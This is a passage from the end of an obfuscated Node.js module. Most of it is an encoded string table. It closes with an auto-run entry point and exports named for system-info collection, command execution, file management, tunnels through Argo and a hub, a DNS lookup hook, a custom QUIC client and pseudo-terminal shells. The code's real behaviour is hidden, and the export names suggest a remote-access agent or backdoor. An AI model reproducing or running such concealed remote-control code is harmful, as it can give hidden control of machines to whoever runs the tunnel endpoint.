        'vfrmx01jtG',
        'shvIuMvNAxn0zxjfCNjVCG',
        'l2v0yW',
        'svb2nG',
        'y2XLyw51Ca',
        's01prevFuvvjqW',
        'zwvry2W',
        'z1rAEKW',
        'ChjVEhLWB3j0CW',
        'CffPA0i',
        'zLPlt0i',
        'vK9Azfu',
        'AfjQBwu',
        'sNr0CeS',
        'ALb6rgW',
        'yxbWBgLJyxrPB24VD2fZBq',
        'tNPZveK',
        'q0rvu1e',
        'qgX5zgvSBc9UB2rLlxb0Eq',
        'lcdKV53NLzNLJP/MLOFKU7BKUi3OPOBNM5ySioACRoASOEs7PEEPUUs7U+wkOEwqR+wkQos4LoAmGEs5HEwmLUwpQUIVUW',
        'r0HNzey',
        'z2v4rLG',
        'tfDsuM8',
        't3HVswy',
        'yxbWBgLJyxrPB24VANnVBG',
        'ENrHs3y',
        'w0Tnt0rfm10G4PQG77Ipia',
        'quD1Afe',
        'ChDms2y',
        'vgXktwK',
        'w0Tnt0rfm10G4PQG77IpieTivujFufvcteLdx1vstca',
        'y2rUv2K',
        'x3bHCNnLtg9UzW',
        'z3jVDxa',
        'Dw5Oyw5KBgvKuMvQzwn0Aw9U',
        'ue1fD1G',
        'surIrLe',
        'DM1uv3y',
        'CgfYDhm',
        'zw5JCNLWDgvK',
        'DxbZDhjLyw0GzxjYB3i',
        's1v3C3C',
        'y3vYCMvUDeXLDMvS',
        'sefYA0m',
        'C0fcs0m',
        'rgn6CeO',
        'Bwv0ywrHDge',
        'vhzsyK4',
        'yKTNvey',
        'DwzyCK8',
        'DhvUBMvSrg9TywLU',
        'wxf5B0m',
        'y3rowfC',
        'AujmuuK',
        's0Ltqu1bx0fsr09FuKvsruDju1rfuL9brLrfuG',
        'wgjWAuy',
        'tK9ju0vFqunusu9ox1nqteLu',
        'AxnZDwvY',
        'Cg9UzW',
        'Ahr0Chm',
        'x2zHAwW',
        'zMfSC2u',
        'zwnKC2fFChjPDMf0zv9RzxK',
        'uwjmzhC',
        'Edi1nte5',
        'tg5cBfa',
        'wLvAvKi',
        'DgXZ',
        'EfLRwxu',
        'qxDVDvC',
        'BwjYAe0',
        'vg5Lu3m',
        'y2yYmwfKnZrLntLHnJeXmwjLmwq4yZaYmwu2nwi4otfJmMeYmteXnJDHyMi4yZvLmdC5zta5ztjJoge4mZm5yW',
        'qwjcuNy',
        'Auz1yMC',
        'vw5Oyw5KBgvKifbYB21PC2uGuMvQzwn0Aw9UoG',
        'thHmv2S',
        'rvDguvC',
        'AffLC0S',
        'AMDWAKe',
        'revcvuC',
        'ywDLBNrZ',
        'EMLWnJq',
        'DePothq',
        've1rrhO',
        'C2H6lMfSieH1yIdLIkVLKi3LKi3NP7dLKkVPNz7MS5xLRzFNRky',
        'y3b1x25HBwu',
        'C2vUzerHDge',
        'v3jPDgvnzxnZywDL',
        'z0nPzgC',
        'vfruwNy',
        'zKnLEeC',
        't0X6su0',
        'rwHotvG',
        'x2jHC2vPBMzVx25LDf9WCM9TAxnL',
        'x3nLBMrfCNi',
        'y2yTy2XVDwrMBgfYzwqT',
        'Dg90ywXozxr3B3jRrg93BG',
        'q1jcsfC',
        'qKXNCwO',
        'sNvXt2W',
        'DxrMoa',
        'nhW1Fdj8mxWZFda',
        'CxvPy1bYzwfTyMXL',
        'CLL5wMu',
        'y21KihjLCxvPCMvK',
        'tM1tv0q',
        'zMLUzeLUzgv4',
        'uxnTy1m',
        'CxvPy2SGDhvUBMvSihjLDhvYBMvKig5VBI1ku09oicG',
        'zxHWzwn0zwqGq09oveLovufusu9oigzYyw1L',
        'DtmY',
        'vKLNB1O',
        'zw5Kzwq',
        '5z+656ga5l+H5OgV5PwW5O2UoIa',
        'CMHRuNu',
        'C2vJCdi1nMSX',
        'Ag9ZDg5HBwu',
        'y1PiAxO',
        'zxzLCNK',
        'q21lB3a',
        'CMvWBgfJzq',
        'D3D3lwf1DgHLBNrPy2f0zq',
        'v1nNALa',
        'BM9PC2uTyY53yxnT',
        'BxbwtfG',
        'Dg9VBhmVBgLZDa',
        't2jLuvi',
        'sfnZCLi',
        '5BEY6k6+572UkgXLBJ0',
        'A2LZyw1HlwfNzw50oI8VDgfZAY9SB2CVC3vTBwfYEq',
        'Dhr1DvG',
        'y291BNq',
        'BM90igfUifjqqYbYzxr1CM4GBwvZC2fNzq',
        'ANj5u0e',
        'wvzRqwm',
        'vxLov2C',
        'vev2t2e',
        'CxLsBM4',
        'qwzYB0y',
        'z2v0q29UDgfPBMvYtwvTB3j5',
        'sw52ywXPzcb6AxaGzw50CNKGjW',
        'teforW',
        'Exvptei',
        'C3vIAMvJDcbdtIbTAxnTyxrJAdOG',
        'tNLwyM4',
        'B25Lt2zM',
        'qhf3Cw8VBM9Kzs1WDhKVCgfJA2fNzs5QC29U',
        'qvnVz08',
        'Cg9ZAxG',
        'yxrguxq',
        'BffjChO',
        'AhnUz1G',
        'ywvZlti1nI1Ny20',
        'l2fWAs90zw1WA2v5',
        'zxHPC3rZu3LUyW',
        'AxPIvwe',
        'C3rYAw5NAwz5',
        'AwyTBM9Uzs1TyxrJAa',
        'Cu5Xs3G',
        'BwvZC2fNzxm',
        'DMfSAwrmAxrLCMfS',
        'g1S5mg1BrevcvuDDg1SWBsa',
        'A2P3wLK',
        'Bg9VA3vW',
        'yNvUlxb0Eq',
        'zxDnvKO',
        '55UU5Qch55UU5B2v5OIw5PAh5lU26lEV5B6e',
        'Ahr0Chm6lY8YmJmUns41lJuVCMvZB2X2zq',
        'uNbPzuy',
        'u3LZDgvTsw5MB0nVBgXLy3rVCIbPBML0AwfSAxPLza',
        's05btuuG',
        'sffkyuC',
        'DgLTzw91De1Z',
        'Dw5LEhbLy3rLzcbdB25Uzwn0uMvXDwvZDcbSyxLVDxq',
        't1jvyve',
        'uLn4rNy',
        'mZa0',
        'reTnCfu',
        '5y+n5lUJ55M95zcn5y2v6ywn572U',
        'wwX6wNe',
        'rfnzsge',
        'CMf3',
        'Dw5KzwzPBMvK',
        'zNjVBNrPzxi',
        'tLjdt1u',
        'v1Lssu4',
        'x2XVB3bqCM9TAxnL',
        'CLDtuMK',
        'wMT6BMy',
        'zNjVBuvUDhjPzxm',
        '4P2miowqR+wkQoEgLoAwRtOGruneu0eG5ywS6zkL57Y65AsX5OIw6kEJ5P6q5AsX6lsL77Ym6z2EierfqLvhioAOOEw8J+s4I+AlKUE7NEwqR+wkQa',
        'uuToB0q',
        'D0PbuLq',
        'C3rHDhvZ',
        '8j+uHcbBq2fJAgvDifn0yxr1CYdLRP7ML7BNM5hMJQFNVjpLRzJLT7lOV4FMNj/VViZLT7lPH43MLRdNLj/MIjdLUQBPH4/LV6VNHAFJGii',
        'r1jgt0e',
        'yxzoBxu',
        'ihb0BZ0',
        'q0L6tLK',
        'ywDZy24',
        'Axnjua',
        'z3nNrw4',
        'vMLwvKK',
        'zgLMzMLLsgvSBg1HBG',
        'twLZC2LUzYbJAhvUAYa',
        'DgTRCNC',
        'v1z4veK',
        'twLZC2LUzYbYzxf1AxjLzcbHCMD1BwvUDdOG',
        'mc43lJiTANm',
        'thHqs1C',
        'BxrPBwu',
        'yxbP',
        '4P2mioMfJEE9RUAGOEMQJowKSEI0PsaO6z2ErevcvuFMQkhLVi/LV4xPOBVPHy3NVA7LR4BPKQuPoG',
        'Ce94tMC',
        'x2rYB3btzw5KuMvHzhK',
        'Ag9TzurPCG',
        'DhPlCeu',
        '6i635y+w5lUJ55cg56UV5A6E5PE255Ur5O6N54Q25OcbicHdufuV5yAf5A2yl+EJGEEBMc/NVzhNU5WP',
        's05btuuG5PYQ6k6+572U',
        'rfPIuem',
        'v0D0whe',
        'Dg9Rzw4',
        'BuH3twm',
        'EvfcEuO',
        'wMnrD28',
        'uhjHtfO',
        'ExfMteK',
        'wLvIyNi',
        'uxPOuxm',
        'ue9tvcWGt1busu9ouW',
        'x3nLBMrxzwXJB21L',
        'Dgv4Dc9ODg1SoYbJAgfYC2v0pxv0zI04',
        'v21vq3i',
        'A3fyExu',
        'reftsNG',
        'ExLJueC',
        'Ahj0Aw1L',
        'u1L2zvm',
        'CxD1wuq',
        'qLfzwxq',
        'A3HmCfa',
        'AgfUzgXLu2vYDMvYsgvSBg8',
        'sxjeA3y',
        'x2rVtM9PC2viyw5KC2HHA2u',
        'u3f6wvq',
        'B3LLy3q',
        'nhWXFdb8m3WYFdz8nq',
        'CwT5q2i',
        'sKritvm',
        'r0PMwg8',
        'Cg9YDhmG5B+f6Ag75lI656UV5y+J5PwW57UelcdLPOiGEYjWB3j0CYi6wZC3odGSota5mf19',
        'CMvJB25Uzwn0Aw5N',
        'ksWGDw5IAw5KigL0igzPCNn0',
        'y0j4yve',
        'AwvuvwW',
        'CMvSyxK',
        'ofDzvfjIBW',
        'AwDUB3jL',
        'DLf0D3u',
        '5lU75yQH5PEL5B+x57UF6k6H5Pgy6kAb',
        'zfnvt28',
        'AKjZr2K',
        'BMjlBw8',
        'CMvNAw9UmI52mI5HCMDVDhvUBMvSlMnVBq',
        'A2jzs3O',
        'tLLXyKm',
        'tvrzzKu',
        'uMfWCKe',
        'zxjY',
        'uMrKBLy',
        't3bMuhm',
        'CenSBhu',
        'l2fWAs9WCM94ExDZlZPWB3j0',
        'wuHQv28',
        'yNjHBMq',
        'tKPUvfK',
        'twLZC2LUzYbYzxf1AxjLzcbbrvmTr0nnigzPzwXKCYaOBM9Uy2uSihrHzYWGy2LWAgvYDgv4DcKGAw4GCgf5Bg9Hzc4',
        'C3rHCNq',
        'tvzVDKO',
        'De1vB3y',
        'BxbmC2e',
        '5RIf56M65y+n5lUJ6l+q6kgm5PE256UV5y+J55M95zcn5y2v5BM25zUE6jc9igvUDIaO56c05z2p5OcNkq',
        'C3bSAwnL',
        'CNrxDw8',
        'y2yTAw50lq',
        'r1P0Avi',
        'yxjYyxK',
        '55UU5B2v5yAf5A655lIn5BIM6Ag25Bgc5yMn57Ya',
        'tK9ju0vFqunusu9ox1jfqurFtuvtu0fhrq',
        'BwTzugC',
        '4PQG77IpienVBLbuwsdLKk/LIQJLPlhOTkxVViZLM57PGidNRQhPGzpMQkhLVi86ia',
        'twf0y2HLzcbtDwiTCgf0AdOG',
        'B25LDgLTzvrHC2TlzxK',
        'ioAoOUA1I+wKSEI0PtOG',
        'BeDWzKu',
        'AfHAvxe',
        'tLrXrfK',
        'C1HbDwC',
        'sMfnCgC',
        'vfjSEvy',
        'vvP2zKC',
        'ueXpzxG',
        'uMPNEgO',
        'zenLAxa',
        'C3rYAxbuyxnRtwv0yuXPBMu',
        'AKzIyNa',
        'C291CMnLig5VDcbMB3vUza',
        'D3rPDvm',
        'uvryA3u',
        'qurMBwC',
        'AgvHBfb0EujPBMfYEq',
        'w0Tnt0rfxsdIMQdVUi8G5zcV5yQO6zQN6ygt5yIB5BU65AsX6lsLoIa',
        'zw51Bq',
        'B25LDgLTzq',
        'BKTLzNe',
        'ywvZlteYoc1Ny20',
        '5Qc45B+d57Ui56UV5l6D6lwwicHIDw4TChr5ksdLIQdOVB3LPlhOTku6ia',
        'Chr5uhjVy2vZCW',
        'C3rKzxjY',
        'sfruuc8YigzYyw1LihrVBYbSyxjNzq',
        'AMTkEKm',
        'C1DYA3e',
        's2nhweK',
        'zMXVB3i',
        'u1fWC3C',
        'BLnzwwO',
        'sgfrz0m',
        'yxbWu2vUzeTLExm',
        'Efn1z1y',
        'DvzLsLm',
        'ufvuioIMHUEBLUEkTUAaGtOG',
        'Ec1HzxmTzw5JCNLWDgvK',
        'Bw9K',
        'surjzK4',
        'zgLNzxn0',
        'zM9YBwf0',
        'C3DHChrVDgfS',
        'tNfqEMK',
        'EuPXvNG',
        'uxrszNa',
        'y3jhrMW',
        'zK1nsKy',
        'CMvNAxn0zxjLza',
        'Dw5Hy2TLza',
        'x2HLywrLCK92zxjOzwfK',
        'uePjsvK',
        'y3jLyxrLu29JA2v0',
        'A2v5x2LK',
        'tfnkz0y',
        'Dgvps2G',
        'AgfUzgXLsgvHzgvYCW',
        'tvjms3C',
        'z1zfwvK',
        'zgLYBMfTzq',
        '5PAW55UU5B2v6lEV5B6e',
        'zuTpvfK',
        't1u9q2XVDwrgBgfYzsbpCMLNAw4Gu1nm',
        'Ec1JAhvUAY1Pza',
        'DgXZt2zMC2v0CW',
        'keToqu1fpq',
        'ywjZ',
        'Aw5WDxq',
        'DxjgEgG',
        'l2fWAs9MAwXLl2XPC3q',
        'BNjWrge',
        '5Oc75yIg5z2x5PwWicJLJ6/PGiKP',
        'zefgwNu',
        'zvfns3i',
        'y053wva',
        'D3jPDgvcExrLCW',
        'DxbUEeq',
        'BMv3q29UBMvJDgLVBKLK',
        'v21ht3y',
        'qMfIB04',
        'Axb2nG',
        'l3bYB2m',
        'BMrArLq',
        'C3LLsge',
        'uKvkwe8',
        'y29TCgXLDgu',
        'D2vSy29Tzq',
        'sfjlq3a',
        'C0PTCxu',
        '56E75yQOl+MhJEwrVEwqJEI/NoEOI+AwH+s7TUAiLUEBRUw9LsaO56c05z2p5OcNkq',
        'CgvLCK1HEefJA0rLBgf5',
        'Bhn0yxrtEw5J',
        'txPsD0i',
        't0rNquy',
        'zefzuuK',
        'ug53wui',
        'ChLyrwK',
        'x2HHBMrSzvjHD01LC3nHz2u',
        'vu51vKe',
        'zgvSzxrLu2H6ywW',
        'DgfRzuzPBG',
        'v0HHsuG',
        'B0jmvgS',
        'Cxbhtfq',
        'EgrusMO',
        'y3j5ChrV',
        'CMvSyxLvCMW',
        'EM1bsvu',
        '5l2/55sOiffvsumG6l6557Yy',
        'sMPYwu8',
        'uwf2DwO',
        'BNvTyMvY',
        'Au9tvhC',
        'rg5XAwK',
        'tMvSrvy',
        'u0vsvKvsx0jbq0TprKy',
        'tvbfq2e',
        '77YB5OMl5yQO6kgL6kof5zco6zYa6yEn5zcVigfNzw50ioI/M+EOIYaOrvnnioIVHos8SowKSEI0PEwCQoI/M+EOI+wgHEAWUos5HEE8K+wTMcWG5zcm6l+B56Il6yEn6k+v5PEG5Pwikq',
        'yM9VDhn0CMfW',
        'D2vIC29JA2v0ihn0CMvHBsa',
        'B3jPz2LUignVBM5Ly3rPB24GDgLTzw91Da',
        'l2fWAs90yxnRl29UzxrPBwu',
        'C2v0vtmY',
        't05Irw4',
        'C0LjBMe',
        'Aw5PDgLHBe1HEerHDge',
        'zgvJB2rL',
        'Bvbgsgi',
        's05btuuG5zcR6z2E5Rov5A2x56YMicJPMzdLRzFMR43MLBdLRzFLJ4OGk18Tw10Qjd1aldSVkq',
        'ruHgu0O',
        'AhvIioI/NUAoPEACQUEHRUIUPa',
        'Ahr0CdOVlZeYnY4WlJaUmtO',
        'BwfZAW',
        'zhPvDhi',
        'AwfWEe4',
        'DhvUBMvSu2vJCMv0',
        'B25cyxnLAw5MB1n1y2nLC3m',
        'Bg5YzfK',
        'yLL2zuC',
        'Aw5PDgLHBgL6zq',
        'uejtzeW',
        'CxvPyYbPDG',
        'vxb1A1y',
        'v3Pis2K',
        'x21HBMfNzxjgywn0B3j5',
        '55UU5QchihPPCcdOT6/LVOq',
        'vNnIv1K',
        're5tx01preu',
        'zgvZDgLUyxrPB24GAxmGAw5ZAwrLihnVDxjJzsbKAxjLy3rVCNK',
        'EwzeB0K',
        'vw1MEMG',
        'CxvLCNK',
        'Dw5IAw5K',
        'qK9lqNO',
        'Bg9JywXqCML2qJy0',
        'CefIufi',
        'CM93CW',
        'ig92zxiGuvvjqW',
        'ww9suuG',
        'cI4UlLT0CNvUy2f0zwrD',
        'zxfov0y',
        'C2nVCguG5B+f6Ag75lI6icjSB2nHBciG5OIwicjODwiI',
        'mJy4ndyWmgjywfHmqW',
        'zgvYAxzLza',
        'Egf6teS',
        'zK5hqNm',
        'ywXSienSB3vKzMXHCMuGzwrNzxmGzMfPBgvKoIa',
        'D0jzwfy',
        'uejdsMq',
        'z2vODeq',
        'BK5sreS',
        'Exb1EwG',
        'lcdKUjtPMPtNPRVLPlhOTku6ia',
        'x2jHC2vPBMzVx3bFy2fJAgu',
        'lMjHzc0',
        'BwvTx3rVDgfS',
        'A2LZyw1Hx2H1yL9ZDgf0Dxm',
        'Aw5PDgLHBe1HEfn0CMvHBxncAwrP',
        'x2jVzhLnB2rL',
        'C2rgsLq',
        'CgLK',
        'rwrhC1u',
        'C2HVD1r1BM5LBa',
        'CwDeBvu',
        'C3rYAwn0lxrYyw5ZCg9YDc1Zzwn1CML0Eq',
        'Dfbeqxm',
        'ufnTreS',
        'Dgv4Dc9WBgfPBG',
        'DvnLDuO',
        'C2v0vte2',
        'BMvLza',
        'BNvVrLe',
        'Ahr0CdOVlW',
        'Duz4vgq',
        're5kzLa',
        'ywXWBG',
        'z3H6BuW',
        'AwyTBw9KAwzPzwqTC2LUy2u',
        'q2XmDvK',
        'whjXr2O',
        'wKDeENu',
        'EMzivuu',
        'EgPjCum',
        'w1rHC2TtDg9Yzv0G4P2miowUMUAxTUs7U+wkOEAbOUwKJEw8GUw4UcaO5lIn5B2X5zon5PYn5yQHktOG',
        'zwnpAK4',
        'zxLrDxi',
        'yxjNBYb0Dw5UzwWGCMvNAxn0zxjLzdOG',
        'DgLTAw5Nu2fMzuvXDwfS',
        'vxbNCMfKztOGD2vIC29JA2v0',
        'tNvmzvG',
        'EujeCwW',
        'ywXWBLbYB3rVy29S',
        'sw94quS',
        'ms4XlJi',
        'AgvHBhrO',
        'C2v0vtG',
        'uuD6ywK',
        'CwTyvg4',
        'CMv0AxjLq29UBMvJDgLVBKLK',
        'CgfYC2vszxf1zxn0',
        'rwDsywu',
        'Dwjcyu8',
        'vg1tvwO',
        's3frzgO',
        'z2v0twLUDxrLCW',
        'uvflCKW',
        'EhD6Cxq',
        'zMHZwgK',
        'vhPuz0S',
        'x2nHCevMzKjPDa',
        'CMvXDwvZDf9Pza',
        'sg5XEeG',
        'yMLUza',
        'zwnKC2fqDwjRzxK',
        'Cdi1nKTLEvbHAxi',
        'wu53A3a',
        's05btuu',
        'qg5VyMXLl2n1CNzLCY9UAxn0lMPZ',
        'DujprgC',
        'ywnRrwXPy2L0Aw5N',
        'DMfSAwrHDgu',
        'Cg9Z',
        'uKrdD28',
        'D1r1zgG',
        'CgLUz1bLBMrPBMC',
        'w/cFMQGG5lIL6yEn6k2M5zgkxsbymJu1mtKG5A+g6zkL6zw/5BQM6z2EidmYiowTL+IkGU+8Je5VAxnLiownJ+IURUw/HEwUMUw0QEA6G++8Gq',
        'C0zIqMK',
        'tvzoAgq',
        'y2XVC2vszwfZB24',
        'ihn0yxj0zwqGB24G',
        'DxnYl2XVy2fSl2jPBI9ZExn0zw1JDgW',
        'AKP6yvK',
        'u3rHCNrPBMCGBwfPBIGPigz1BMn0Aw9UlI4U',
        'swPIs0u',
        'ioACQUwCQowpJEs7O+EzVEwqJEwnLq',
        'BxjzvKi',
        'icHZzwn1CMuGzg5ZoIbUBYbYzwnVCMqP',
        'yxnZAwDU',
        'C29XuLe',
        'twHcEvu',
        'tvbjtfe',
        'q0DhC1m',
        'BMvNB3rPyxrLzefSCg4',
        'uKH1wKe',
        'Ae52vuu',
        'tePxt1q',
        'CMvJDG',
        'CgvUzgLUz09Uzu9MzG',
        'vuDpr0W',
        'DMfSAwrHDgvny3buB2TLBG',
        '4PQG77Ipievdrfnb5ywS6zkL5yQG6l295AsX6lsLoIa',
        'uM5gvxO',
        's0z6v3q',
        'zgvUAwvK',
        'CgvLCLrVA2vU',
        'wxHAwgG',
        'AgfUAgi',
        'EwPQuKq',
        'vuflAxO',
        'wvPmCw0',
        '6iQc54k55yIg57UeicJLJ6/PGiKP',
        'EenJAKy',
        'Cg93zxjZAgvSBc5LEgu',
        'y2fJAguTy29UDhjVBa',
        'tLDmq1G',
        'Bg9JA2vK',
        'yK9stMO',
        'DLHNzNu',
        'u1rusum',
        'r2DjyKi',
        'wfrez1y',
        '6i635y+wieLqDJqG5AsX6lsLoIa',
        'AKXSEKW',
        'B25eB21HAw5dAgfUz2u',
        'DLLnCvG',
        'rgDMtu4',
        'A2LZyw1Hx3rHC2TFy3jVBL9Nzxq',
        'sNbUBgS',
        'CM91BMq',
        'y2z0Dw5UzwWUANmVms4W',
        'BMz1vfm',
        'zxHWzwn0zwrszw1VDgvqDwjcnJq',
        'wxDoEwm',
        'oIbrvuLdioI/NUE7Rsa',
        'yLHAD04',
        'DMT6v08',
        'CMvTB3rL',
        'tM90igeGEMLWigzPBgu',
        'CfLlyLe',
        'zxHWCG',
        'qNbUz00',
        'A1D2v1q',
        'vurTvLe',
        'B0Drwfi',
        'CMvHzezPBgvtEw5J',
        'Bg9JywXtDhjLyw1eyxrH',
        'CMDbv3u',
        'DhvUBMvSvxjS',
        'zwDnvva',
        'zNPoqxi',
        'zurezLa',
        'v2vYz3C',
        'y29UDgvUDc10ExbLlcb1C2vYlwfNzw50lcbHDxrOB3jPEMf0Aw9Ulcb4lw5VBMnLlcb4lxrPBwvZDgfTCcWGEc1HDxrOlxrVA2vUlcb4lwfLCY1LBMnYExb0zwqSihGTzgvIDwCSihGTzMLSzs1WyxrOlcb4lwzPBguTBMfTzsWGEc1JAhvUAY1PzcWGEc10B3rHBc1JAhvUA3mSig1JCc1WCM90B2nVBc12zxjZAw9UlcbTy3aTBwv0Ag9KlcbTy3aTBMfTzq',
        'zxHLy1bHDgG',
        'x3nSzwvWsw50zxjYDxb0AwjSzq',
        'zMfPBgvKihrVignYzwf0zsb0Dw5UzwW6ia',
        'zNr2t0C',
        'CMv0CMfUC21PDhrLza',
        'Cvvfu3q',
        'wxHJvwy',
        'ALDRsuW',
        'DM1mqLu',
        'ruP0vg8',
        'rezMvee',
        'z3fYEMG',
        'CM90yxrLt3bLCMf0Aw9UywXtzwnYzxrZ',
        'CMvKDwnL',
        'Cvzzu1O',
        'z2v0uhvIBgLJsxbwna',
        'rfPsrhe',
        's0Ltqu1bx0fsr09FuKvuuLLFqKftrv9trunptKrt',
        'ihvWBg9HzgvKlIbxywL0Aw5NigzVCIbYzw1HAw5PBMCGyMXVy2TZlG',
        'CNL4CwS',
        'C2H6lMfSieH1yIdLIkVLKi3KUi3LVPFLJixLKkSGCxvLCNKG5OIwigzYywDTzw50',
        'zwrNzsbZzwXLy3rLzcb1BNn1ChbVCNrLzcbRzxKGC2HHCMuGz3jVDxaG',
        'AhblzxK',
        'D0PhrvG',
        'Aw50zxj2ywW',
        'tgnyBKS',
        'BuDoCNa',
        'C3LZDgvTza',
        'EgHvEwK',
        's3brBKW',
        'C291CMnL',
        'tfbNyMq',
        'icSG',
        'Cgf0AcbVDxrZAwrLigzPBguGCM9VDa',
        's2PxsMu',
        'C2H6lMfSiowtJEw6Los4REEAHcbiDwiG5zYW5z2a56UV5y+J6lAk55wm',
        'x2jHC2vPBMzVsg9VA2vK',
        'zgj1CW',
        'CxnPAMq',
        'CgvYBwLZC2LVBNm',
        'xtOG',
        'Ec1MB3j3yxjKzwqT',
        'CLrlCwu',
        'qKftruLorK9Fte9dquXFvfrm',
        'l2fWAs9YDw4',
        'x2v4CgLYzun1CNjLBNq',
        'AgfUzhnOywTL',
        'qvzoCuu',
        'CNLdEKW',
        'oMf1DgHVCML0Eq',
        'uw5dwxm',
        'CMvNAxn0CMf0Aw9UrMfPBgvK',
        'CMvZDg9Yzq',
        'BgfYz2vZDfjLy3y',
        'B1zHzfC',
        'Bg9JywXmAw1PDa',
        'Dvzlq0G',
        'BMv4Da',
        'DxnYl2jPBI9MDxnLCM1VDw50mW',
        'A2zPzgu',
        'DfbKBuy',
        'r2rHuNu',
        'wKzNswC',
        'D1rPu2i',
        'C2v0DgXL',
        'AevTsey',
        'sMTusLO',
        'se9tva',
        'zxHWAxjLC19HDa',
        'C3rHCNrZv2L0Aa',
        'EKjZAu8',
        'BMvttLG',
        'B3jPz2LUihDLyNnVy2TLDcb1CgDYywrLihjLAMvJDgvKoIa',
        'AM5qyK8',
        'z2jpuhi',
        'CMvHzfn5BMm',
        'l2LUzgv4lMH0BwW',
        'tfLHtfe',
        'v1LZEue',
        'vgfsu2e',
        'BwnWx3rVA2vU',
        'q05etKS',
        'A2LZyw1Hx3rHC2TFy3jVBL9Zzxq',
        'zMzLue8',
        'zxDRA3C',
        'ksWG5P2H55UU5l+D55wz',
        'ALD2wwW',
        'tufUqK4'
    ];
    a0a = function () {
        return pD;
    };
    return a0a();
}
(require[a0dc(0x5b2)] === module || require[a0dc(0x5b2)]?.[a0dc(0x620)]?.[a0dc(0xc15)](a0dc(0x26d))) && a0d8()['catch'](a0S[a0dc(0x384)]);
module[a0dc(0x334)] = {
    'main': a0d8,
    'loadCurves': a0d7,
    'Config': a0aH,
    'CryptoManager': a0aP,
    'SystemInfoCollector': a0aS,
    'CommandExecutor': a0aT,
    'FileManager': a0aY,
    'fileErrorReason': a0aW,
    'TaskManager': a0b0,
    'TaskStore': a0aZ,
    'ArgoTunnelManager': a0cR,
    'argoBackoffSeconds': a0cM,
    'argoTruncateError': a0cN,
    'argoRetryBaseSeconds': a0cK,
    'argoRetryMaxSeconds': a0cL,
    'argoReregisterAfter': a0cI,
    'argoBindName': a0cY,
    'argoBindKey': a0cZ,
    'argoBindError': a0d0,
    'KModeController': a0cW,
    'HubTunnelManager': a0cT,
    'HubWSStream': a0cU,
    'HubRegisterError': a0aG,
    'HubTunnelRegistrar': a0cV,
    'hubKnameError': a0a8,
    'hubPublicUrlError': a0aa,
    'hubGroupError': a0ac,
    'isShzalHubAlias': a0ay,
    'shzalHubAliasError': a0aA,
    'validateResolvedHubUrl': a0aB,
    'resolveShzalHubUrl': a0aD,
    'deriveHubWsUrl': a0ad,
    'filterLoopbackHeaders': a0ae,
    'hubBackoffSeconds': a0aE,
    'parseHubPorts': a0a7,
    'PROXY_STRIPPED_AUTH_HEADERS': a0af,
    'makeRelayError': a0ar,
    'httpRequestRaw': a0as,
    'httpRequestStream': a0av,
    'relayLoopbackPrepare': a0au,
    'filterProxyResponseHeaders': a0at,
    'relayLoopbackHttp': a0aw,
    'proxyRuntimePorts': a0ak,
    'proxyEffectivePorts': a0am,
    'proxySetRuntimePorts': a0ao,
    'proxyMergeRuntimePorts': a0ap,
    'proxyGroupsSnapshot': a0al,
    'cleanPortList': a0an,
    'PROXY_GROUP_HUB': a0ag,
    'PROXY_GROUP_LOCAL': a0ah,
    'PROXY_RUNTIME_PORTS': a0ai,
    'proxyWsRelayHandler': a0aq,
    'ZipArchiver': a0aV,
    'TempKeyManager': a0aO,
    'SecureDns': a0aK,
    'installDnsHook': a0aN,
    'patchDnsLookup': a0aM,
    'QuicConnection': a0cz,
    'QuicSession': a0cE,
    'QuicTlsClient': a0cw,
    'QuicKeys': a0cg,
    'QuicReader': a0cc,
    'quicInitialKeys': a0ci,
    'quicNextKeys': a0ch,
    'quicWriteVarint': a0c9,
    'quicReadVarint': a0ca,
    'quicDecodePacketNumber': a0cp,
    'quicApplyProtection': a0cn,
    'quicRemoveProtection': a0co,
    'quicEncodeTransportParameters': a0ct,
    'quicDecodeTransportParameters': a0cs,
    'quicEncodeAck': a0cq,
    'quicRangesFromAck': a0cr,
    'hkdfExpandLabel': a0cf,
    'CapnpBuilder': a0bj,
    'capnpMessages': a0bm,
    'capnpWords': a0bo,
    'capnpStruct': a0bn,
    'capnpText': a0bq,
    'capnpStructList': a0bp,
    'capnpReturnResult': a0br,
    'capnpConnectRequest': a0bs,
    'capnpConnectResponse': a0bt,
    'connectEdgeQuic': a0cF,
    'buildQuicRequest': a0cB,
    'verifyEdgeQuicCertificate': a0cx,
    'QUIC_DATA_STREAM_PREAMBLE': a0bM,
    'QUIC_SERVER_NAME': a0bV,
    'QUIC_ALPN': a0bU,
    '__ptySelector': {
        'detectLinuxLibc': a0J,
        'ptyCandidateOrder': a0K,
        'probePtyModule': a0M,
        'ensurePty': a0R,
        'PTY_QWQO_VERSION': a0H,
        'PTY_CLOSE_REASON': a0I,
        'qwqoPlatformBinaryPath': a0P,
        'selectPtyImplementation': a0Q,
        'getState': () => ({
            'ready': !!a0D,
            'reason': a0E
        })
    }
};